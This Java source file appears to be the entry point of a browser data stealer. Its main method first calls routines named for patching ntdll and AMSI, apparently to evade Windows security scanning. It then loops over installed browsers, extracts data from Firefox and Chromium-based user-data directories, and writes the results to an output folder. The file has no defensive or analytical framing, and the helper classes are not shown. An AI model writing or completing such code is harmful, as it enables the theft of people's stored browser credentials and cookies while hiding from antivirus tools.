package app;

import java.nio.file.*;

public class Run {

    public static void main(String[] args) {
        Patch.ntdll();
        Patch.amsi();

        Path out;
        if (args.length >= 1)
            out = Path.of(args[0]).toAbsolutePath();
        else
            out = Path.of(jarDir(), "output").toAbsolutePath();

        try { Files.createDirectories(out); } catch (Exception e) { }

        System.out.println("[*] scanning...");

        for (Browser b : Browser.values()) {
            if (b == Browser.FIREFOX) {
                Firefox.extract(out);
                continue;
            }
            if (!b.chromium()) continue;
            Path ud = b.userData();
            if (ud == null || !Files.isDirectory(ud)) continue;
            System.out.println("[*] " + b.label());
            Chromium.extract(b, out);
        }

        System.out.println("[*] done -> " + out);
    }

    private static String jarDir() {
        try {
            return Path.of(Run.class.getProtectionDomain()
                    .getCodeSource().getLocation().toURI()).getParent().toString();
        } catch (Exception e) {
            return ".";
        }
    }
}
